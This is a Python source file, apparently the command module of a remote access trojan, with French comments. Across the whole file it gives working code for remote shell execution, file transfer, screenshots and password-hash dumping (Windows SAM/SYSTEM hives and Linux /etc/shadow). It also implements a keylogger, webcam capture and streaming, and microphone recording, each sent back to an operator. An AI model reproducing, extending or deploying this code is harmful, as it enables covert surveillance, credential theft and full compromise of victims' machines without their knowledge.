import base64
import io
import logging
import os
import platform
import subprocess
import threading

from rat.common.protocol import send_msg

log = logging.getLogger(__name__)

_keylog_listener = None
_keylog_buffer = []
_keylog_lock = threading.Lock()


# renvoie la liste des commandes dispo
def handle_help(**_kwargs):
    return {"commands": {name: info["desc"] for name, info in COMMANDS.items()}}


# telecharge un fichier depuis la machine cible
def handle_download(path, **_kwargs):
    path = os.path.expanduser(path)
    if not os.path.isfile(path):
        return {"error": f"file not found: {path}"}
    with open(path, "rb") as fh:
        data = base64.b64encode(fh.read()).decode()
    return {"filename": os.path.basename(path), "data": data}


# envoie un fichier vers la machine cible
def handle_upload(path, data, **_kwargs):
    path = os.path.expanduser(path)
    raw = base64.b64decode(data)
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    with open(path, "wb") as fh:
        fh.write(raw)
    return {"written": len(raw), "path": path}


# execute une commande shell sur la machine
def handle_shell(command, **_kwargs):
    try:
        result = subprocess.run(
            command,
            shell=True,
            capture_output=True,
            timeout=30,
        )
        return {
            "stdout": result.stdout.decode(errors="replace"),
            "stderr": result.stderr.decode(errors="replace"),
            "returncode": result.returncode,
        }
    except subprocess.TimeoutExpired:
        return {"error": "command timed out after 30 seconds"}


# recupere la config reseau (ipconfig ou ip addr)
def handle_ipconfig(**_kwargs):
    if platform.system() == "Windows":
        cmd = "ipconfig /all"
    else:
        cmd = "ip addr 2>/dev/null || ifconfig 2>/dev/null || cat /proc/net/if_inet6 /proc/net/fib_trie 2>/dev/null"
    result = subprocess.run(cmd, shell=True, capture_output=True, timeout=10)
    output = result.stdout.decode(errors="replace")
    if not output:
        output = result.stderr.decode(errors="replace")
    return {"output": output}


# capture l'ecran avec mss
def handle_screenshot(**_kwargs):
    try:
        import mss
        from PIL import Image
    except ImportError as exc:
        return {"error": f"missing dependency: {exc.name}"}

    with mss.mss() as sct:
        raw = sct.grab(sct.monitors[0])
        img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
        buf = io.BytesIO()
        img.save(buf, format="PNG")
        return {"data": base64.b64encode(buf.getvalue()).decode(), "format": "png"}


# cherche des fichiers par nom dans un dossier
def handle_search(pattern, start_dir=".", **_kwargs):
    start_dir = os.path.expanduser(start_dir)
    matches = []
    pattern_lower = pattern.lower()
    limit = 100
    for root, _dirs, files in os.walk(start_dir):
        for name in files:
            if pattern_lower in name.lower():
                matches.append(os.path.join(root, name))
                if len(matches) >= limit:
                    return {"matches": matches, "truncated": True}
    return {"matches": matches, "truncated": False}


# dump les hash de mots de passe (SAM sous Windows, shadow sous Linux)
def handle_hashdump(**_kwargs):
    if platform.system() == "Windows":
        try:
            sam = subprocess.run(
                ["reg", "save", "HKLM\\SAM", "sam.hiv", "/y"],
                capture_output=True,
                timeout=10,
            )
            system = subprocess.run(
                ["reg", "save", "HKLM\\SYSTEM", "system.hiv", "/y"],
                capture_output=True,
                timeout=10,
            )
            files = {}
            for name in ("sam.hiv", "system.hiv"):
                if os.path.isfile(name):
                    with open(name, "rb") as fh:
                        files[name] = base64.b64encode(fh.read()).decode()
                    os.remove(name)
            if not files:
                return {
                    "error": "failed to dump registry hives",
                    "sam_stderr": sam.stderr.decode(errors="replace"),
                    "system_stderr": system.stderr.decode(errors="replace"),
                }
            return {"files": files}
        except Exception as exc:
            return {"error": str(exc)}
    else:
        shadow_path = "/etc/shadow"
        if not os.path.isfile(shadow_path):
            return {"error": f"{shadow_path} not found"}
        try:
            with open(shadow_path) as fh:
                return {"shadow": fh.read()}
        except PermissionError:
            return {"error": f"permission denied reading {shadow_path}"}


# keylogger : demarre, arrete ou recupere les frappes
def handle_keylogger(action="dump", **_kwargs):
    global _keylog_listener

    try:
        from pynput import keyboard
    except ImportError:
        return {"error": "pynput not available"}

    if action == "start":
        if _keylog_listener is not None:
            return {"status": "already running"}

        def on_press(key):
            with _keylog_lock:
                try:
                    _keylog_buffer.append(key.char)
                except AttributeError:
                    _keylog_buffer.append(f"[{key.name}]")

        _keylog_listener = keyboard.Listener(on_press=on_press)
        _keylog_listener.start()
        return {"status": "started"}

    elif action == "stop":
        if _keylog_listener is None:
            return {"status": "not running"}
        _keylog_listener.stop()
        _keylog_listener = None
        return {"status": "stopped"}

    elif action == "dump":
        with _keylog_lock:
            data = "".join(_keylog_buffer)
            _keylog_buffer.clear()
        return {"keys": data}

    return {"error": f"unknown action: {action}"}


# prend une photo avec la webcam
def handle_webcam_snapshot(**_kwargs):
    try:
        import cv2
    except ImportError:
        return {"error": "opencv not available"}

    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        return {"error": "cannot open webcam"}
    ret, frame = cap.read()
    cap.release()
    if not ret:
        return {"error": "failed to capture frame"}
    ok, buf = cv2.imencode(".jpg", frame)
    if not ok:
        return {"error": "failed to encode frame"}
    return {"data": base64.b64encode(buf.tobytes()).decode(), "format": "jpeg"}


# stream la webcam pendant X secondes
def handle_webcam_stream(sock, duration=10, **_kwargs):
    try:
        import cv2
    except ImportError:
        send_msg(sock, {"error": "opencv not available"})
        return

    import time

    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        send_msg(sock, {"error": "cannot open webcam"})
        return

    send_msg(sock, {"streaming": True})
    fps = 15
    interval = 1.0 / fps
    end_time = time.monotonic() + duration

    try:
        while time.monotonic() < end_time:
            ret, frame = cap.read()
            if not ret:
                break
            ok, buf = cv2.imencode(".jpg", frame)
            if ok:
                send_msg(sock, {"frame": base64.b64encode(buf.tobytes()).decode()})
            time.sleep(interval)
    finally:
        cap.release()
        send_msg(sock, {"stream_end": True})


# enregistre le son du micro
def handle_record_audio(duration=5, **_kwargs):
    try:
        import numpy as np
        import sounddevice as sd
    except ImportError as exc:
        return {"error": f"missing dependency: {exc.name}"}

    import wave

    samplerate = 44100
    channels = 1

    try:
        recording = sd.rec(
            int(samplerate * duration),
            samplerate=samplerate,
            channels=channels,
            dtype="int16",
        )
        sd.wait()
    except Exception as exc:
        return {"error": str(exc)}

    buf = io.BytesIO()
    with wave.open(buf, "wb") as wf:
        wf.setnchannels(channels)
        wf.setsampwidth(2)
        wf.setframerate(samplerate)
        wf.writeframes(recording.tobytes())

    return {"data": base64.b64encode(buf.getvalue()).decode(), "format": "wav"}


# chaque commande avec sa fonction et sa description
COMMANDS = {
    "help": {"fn": handle_help, "desc": "list available commands"},
    "download": {"fn": handle_download, "desc": "download a file from the agent"},
    "upload": {"fn": handle_upload, "desc": "upload a file to the agent"},
    "shell": {"fn": handle_shell, "desc": "execute a shell command"},
    "ipconfig": {"fn": handle_ipconfig, "desc": "show network configuration"},
    "screenshot": {"fn": handle_screenshot, "desc": "take a screenshot"},
    "search": {"fn": handle_search, "desc": "search for files"},
    "hashdump": {"fn": handle_hashdump, "desc": "dump password hashes"},
    "keylogger": {"fn": handle_keylogger, "desc": "start/stop/dump keylogger"},
    "webcam_snapshot": {"fn": handle_webcam_snapshot, "desc": "take a webcam snapshot"},
    "webcam_stream": {"fn": handle_webcam_stream, "desc": "stream webcam video"},
    "record_audio": {"fn": handle_record_audio, "desc": "record audio from microphone"},
}
